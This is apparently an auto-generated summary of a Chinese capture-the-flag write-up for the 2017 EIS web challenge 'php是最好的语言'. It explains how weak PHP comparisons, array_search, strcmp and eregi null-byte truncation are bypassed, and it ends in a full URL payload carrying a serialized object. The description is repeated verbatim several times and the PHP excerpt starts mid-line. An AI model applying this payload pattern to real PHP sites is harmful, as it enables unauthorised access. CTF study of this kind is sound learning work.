# php是最好的语言

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D5B4E6197A525905`
> Repository: susers/Writeups
> Original path: 2017/EIS/Web/php是最好的语言.md
> Source: https://github.com/susers/Writeups/blob/2b7977525e55889777895ac24b38ec87ca923d70/2017/EIS/Web/php是最好的语言.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** 2017
**Difficulty:** 

## Description

访问index.php.bak即可获取源码： param1处可以用php比较字符串与数字时的特性绕过：“2014xxxx”>"2011" param2处可以用array_search的弱比较特性绕过 eregi存在00截断漏洞可绕过 总的payload为：

## Concept

访问index.php.bak即可获取源码： param1处可以用php比较字符串与数字时的特性绕过：“2014xxxx”>"2011" param2处可以用array_search的弱比较特性绕过 eregi存在00截断漏洞可绕过 总的payload为：

## Objective

Reproduce the documented solution for php是最好的语言 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- writeup
- writeup (command 2)

## Phases

### analysis: writeup

访问index.php.bak即可获取源码： param1处可以用php比较字符串与数字时的特性绕过：“2014xxxx”>"2011" param2处可以用array_search的弱比较特性绕过 eregi存在00截断漏洞可绕过 总的payload为：

```php
2017)?$v1=1:NULL;
    }
    if(is_array(@$a["param2"])){
        if(count($a["param2"])!==5 OR !is_array($a["param2"][0])) die("nope");
        $pos = array_search("nudt", $a["param2"]);
        $pos===false?die("nope"):NULL;
        foreach($a["param2"] as $key=>$val){
            $val==="nudt"?die("nope"):NULL;
        }
        $v2=1;
    }
}
$c=@$_GET['egg'];
$d=@$_GET['fish'];
if(@$c[1]){
    if(!strcmp($c[1],$d) && $c[1]!==$d){
        eregi("M|n|s",$d.$c[0])?die("nope"):NULL; 
        strpos(($c[0].$d), "MyAns")?$v3=1:NULL;
    }
}
if($v1 && $v2 && $v3){
    include "flag.php";
    echo $flag;
}

?>
```

### analysis: writeup (command 2)

访问index.php.bak即可获取源码： param1处可以用php比较字符串与数字时的特性绕过：“2014xxxx”>"2011" param2处可以用array_search的弱比较特性绕过 eregi存在00截断漏洞可绕过 总的payload为：

Documented artifact:
index.php?foo=a:2:{s:6:"param1";s:6:"2019Tx";s:6:"param2";a:5:{i:0;a:1:{i:0;i:0;}i:1;i:1;i:2;i:2;i:3;i:3;i:4;i:0;}}&egg[1][]=1&fish=%00&egg[0]=sdasMyAns

## Source

- Repository: `susers/Writeups`
- Path: `2017/EIS/Web/php是最好的语言.md`
- Commit: `2b7977525e55889777895ac24b38ec87ca923d70`
- URL: https://github.com/susers/Writeups/blob/2b7977525e55889777895ac24b38ec87ca923d70/2017/EIS/Web/php是最好的语言.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
